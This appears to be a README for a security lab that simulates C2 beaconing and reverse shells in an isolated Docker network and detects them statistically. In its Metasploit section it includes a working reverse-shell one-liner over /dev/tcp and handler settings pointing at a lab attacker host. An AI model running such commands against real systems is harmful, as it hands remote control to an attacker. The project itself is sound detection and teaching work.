# C2 Beaconing & Reverse Shell Network Detection

> Simulates command-and-control beaconing with configurable jitter, then detects it statistically using the Coefficient of Variation (CV) of inter-arrival times — the same distributional approach used by enterprise NDR platforms.

![MITRE ATT&CK T1071](https://img.shields.io/badge/MITRE%20ATT%26CK-T1071%20Application%20Layer%20Protocol-red)
![MITRE ATT&CK T1059](https://img.shields.io/badge/MITRE%20ATT%26CK-T1059%20Command%20%26%20Scripting-red)
![MITRE ATT&CK T1105](https://img.shields.io/badge/MITRE%20ATT%26CK-T1105%20Ingress%20Tool%20Transfer-red)
![Python](https://img.shields.io/badge/Python-3.10+-blue?logo=python)

---

## Objective

Demonstrates **behavioral network detection** for two of the most critical post-compromise indicators:

1. **C2 beaconing** — automated periodic connections that exfiltrate data or receive commands from an attacker
2. **Reverse shells** — persistent interactive sessions disguised as low-bandwidth TCP connections

The detection uses **statistical signal analysis** rather than static signatures: a beacon with jitter cannot be detected by matching a fixed time interval, but it cannot hide from distributional analysis of its inter-arrival times.

---

## Architecture

```
┌────────────────────────────────────────────────────────┐
│  Isolated Docker Network: c2-lab (172.22.0.0/24)       │
│  internal: true — no internet egress                    │
│                                                         │
│  ┌──────────────────┐  HTTP GET /beacon?id=...         │
│  │  victim          │  every 30s ± 15% jitter          │
│  │  beacon_         │ ──────────────────────────────►  │
│  │  simulator.py    │                                   │
│  │  172.22.0.50     │  TCP :4444 reverse shell         │
│  └──────────────────┘ ──────────────────────────────►  │
│                                  ┌───────────────────┐  │
│                                  │  C2 Listener      │  │
│                                  │  172.22.0.10      │  │
│                                  │  :8080 + :4444    │  │
│                                  └───────────────────┘  │
└────────────────────────────────────────────────────────┘
              │
         tshark captures all traffic
              │
    ┌─────────▼──────────────────────────────────────┐
    │  detect_beaconing.py                            │
    │                                                 │
    │  Per (src, dst, port) flow:                     │
    │    IAT = inter-arrival times                    │
    │    CV  = σ(IAT) / μ(IAT)                        │
    │    CV < 0.30 + n ≥ 10 → BEACONING alert        │
    │                                                 │
    │  Per session:                                   │
    │    duration > 60s + bps < 100 → REVERSE SHELL  │
    └────────────┬────────────────────────────────────┘
                 │ JSON report
         configs/splunk_detection_rules.spl
```

---

## Tools & Stack

| Tool | Purpose |
|------|---------|
| Python 3 + requests | `beacon_simulator.py` — jitter-aware HTTP beacon |
| Python 3 + statistics | `detect_beaconing.py` — CV-based detector |
| tshark | PCAP capture and CSV export |
| Docker | Air-gapped attacker + victim lab |
| Netcat / Metasploit | Reverse shell setup |
| Splunk Free / ELK | SIEM correlation |

---

## Setup

```bash
# 1. Start the isolated C2 lab
cd docker/
docker compose up -d

# Watch beacons arrive in real-time
docker compose logs -f c2-listener

# 2. Capture traffic on the c2-lab bridge
BRIDGE=$(docker network inspect 03-c2-beaconing-detection_c2-lab \
    | python3 -c "import json,sys; d=json.load(sys.stdin); \
      print(d[0]['Options'].get('com.docker.network.bridge.name','br-c2'))" 2>/dev/null \
    || ip link | grep -o 'br-[a-z0-9]*' | head -1)

sudo tshark -i "$BRIDGE" \
    -T fields -E header=y -E separator=, -E quote=d \
    -e frame.time_epoch -e ip.src -e ip.dst \
    -e tcp.srcport -e tcp.dstport -e tcp.flags -e frame.len \
    > captures/beacon_traffic.csv
```

---

## How to Run

### Beacon simulator (standalone)

```bash
pip3 install requests

# Default: 30s interval, 15% jitter, connects to localhost:8080
python3 src/beacon_simulator.py \
    --url http://172.22.0.10:8080/beacon \
    --interval 30 \
    --jitter 0.15 \
    --count 20 \
    --output-json | jq '{seq:.sequence, ts:.timestamp, ok:.success}'

# High jitter (harder to detect)
python3 src/beacon_simulator.py \
    --url http://172.22.0.10:8080/beacon \
    --interval 60 \
    --jitter 0.40 \
    --count 20

# Persist beacon log to file
python3 src/beacon_simulator.py \
    --url http://172.22.0.10:8080/beacon \
    --interval 30 --jitter 0.15 \
    --duration 600 \
    --log-file samples/beacon_log.jsonl
```

### Netcat listener (manual)

```bash
# Simple HTTP-ish listener
while true; do
    printf "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK" | nc -lvnp 8080
done
```

### Metasploit reverse shell

```bash
# In msfconsole:
use exploit/multi/handler
set PAYLOAD linux/x86/shell/reverse_tcp
set LHOST 172.22.0.10
set LPORT 4444
exploit -j

# On victim:
bash -i >& /dev/tcp/172.22.0.10/4444 0>&1
```

### Run the detector

```bash
python3 src/detect_beaconing.py \
    --csv captures/beacon_traffic.csv \
    --cv-threshold 0.30 \
    --min-samples 10 \
    --pretty \
    --output samples/detection_report.json
```

---

## Sample Output

### Detector stderr

```
2026-04-24T15:42:10  [INFO    ]  Loading  captures/beacon_traffic.csv
2026-04-24T15:42:10  [INFO    ]  Loaded 4821 packets
2026-04-24T15:42:10  [INFO    ]  Found 12 distinct flows
2026-04-24T15:42:11  [WARNING ]  BEACONING  1 flow(s) detected:
2026-04-24T15:42:11  [WARNING ]    [HIGH    ]  172.22.0.50 → 172.22.0.10:8080  interval=30.2s  CV=0.097  n=18
2026-04-24T15:42:11  [WARNING ]  REVERSE SHELL  1 candidate(s) detected:
2026-04-24T15:42:11  [WARNING ]    [CRITICAL]  172.22.0.50 → 172.22.0.10:4444  duration=423s  bps=21.1
```

### JSON detection report (`samples/sample_detection_report.json`)

```json
{
  "summary": { "beaconing_alerts": 1, "reverse_shell_alerts": 1, "total_alerts": 2 },
  "beaconing_detections": [{
    "detection_type": "beaconing",
    "src_ip": "172.22.0.50",
    "dst_ip": "172.22.0.10",
    "dst_port": 8080,
    "beacon_interval_secs": 30.21,
    "cv": 0.097,
    "jitter_estimate_pct": 9.7,
    "sample_count": 18,
    "severity": "HIGH"
  }],
  "reverse_shell_detections": [{
    "detection_type": "reverse_shell_candidate",
    "dst_port": 4444,
    "duration_secs": 423.0,
    "bytes_per_sec": 21.07,
    "severity": "CRITICAL"
  }]
}
```

---

## Detection Logic

### Why Coefficient of Variation?

The **CV = σ/μ** is dimensionless — it measures relative variation regardless of the absolute beacon period. This is crucial: a 30s beacon with 3s jitter and a 300s beacon with 30s jitter are both "10% jitter" and both produce CV ≈ 0.10.

**The theoretical baseline**: For completely random (Poisson) traffic, inter-arrival times follow an **exponential distribution** whose CV is always exactly **1.0** by definition. Any CV < 0.30 falls in a regime that random processes cannot naturally produce — it requires an automated, rate-controlled sender.

| CV Range | Interpretation | Action |
|----------|---------------|--------|
| 0.00 – 0.05 | Near-perfect timer | CRITICAL |
| 0.05 – 0.12 | Real malware (low jitter) | HIGH |
| 0.12 – 0.20 | Real malware (moderate jitter) | MEDIUM |
| 0.20 – 0.30 | Borderline — aggressive jitter or heartbeats | Investigate |
| 0.30 – 1.00 | Human-initiated or API with retry logic | Normal |

### Reverse shell heuristic

Legitimate connections transfer bulk data (KB to MB/sec). An interactive shell
carries only keystrokes and command output (~10–200 bytes per interaction) over
sessions lasting minutes to hours. The combined signal `duration > 60s AND
bytes/sec < 100 AND port NOT IN trusted_ports` has very few legitimate
explanations.

---

## Limitations & Future Work

| Limitation | Impact | Mitigation |
|-----------|--------|-----------|
| High jitter (50%+) can push CV above 0.30 | Attacker evasion | Increase `--cv-threshold` to 0.40, require longer observation |
| Beacon over port 443 looks like HTTPS | Evades port-based shell detection | TLS inspection or JA3 fingerprint matching |
| Slow beacon (24h interval) has few samples in 1h window | `min-samples=10` not reached | Extend lookback window to 7 days |
| Single-source analysis | Distributed beaconing (multiple IPs) missed | Add campaign clustering by destination IP |

---

## References

| Reference | ID / Link |
|-----------|-----------|
| MITRE ATT&CK — Application Layer Protocol: Web Protocols | [T1071.001](https://attack.mitre.org/techniques/T1071/001/) |
| MITRE ATT&CK — Command and Scripting Interpreter | [T1059](https://attack.mitre.org/techniques/T1059/) |
| MITRE ATT&CK — Ingress Tool Transfer | [T1105](https://attack.mitre.org/techniques/T1105/) |
| Cobalt Strike sleep + jitter documentation | https://www.cobaltstrike.com/blog/beacon-sleep-and-jitter/ |
| Hunter et al. — "Detecting Beaconing Behavior" (SANS) | https://www.sans.org/white-papers/36842/ |

---

## Project Structure

```
03-c2-beaconing-detection/
├── src/
│   ├── beacon_simulator.py    # Jitter-aware HTTP C2 beacon
│   └── detect_beaconing.py    # CV-based statistical detector
├── configs/
│   └── splunk_detection_rules.spl   # 5 SPL rules: beaconing + reverse shell
├── samples/
│   └── sample_detection_report.json
├── docker/
│   └── docker-compose.yml     # Air-gapped C2 listener + victim
├── docs/
└── screenshots/
```
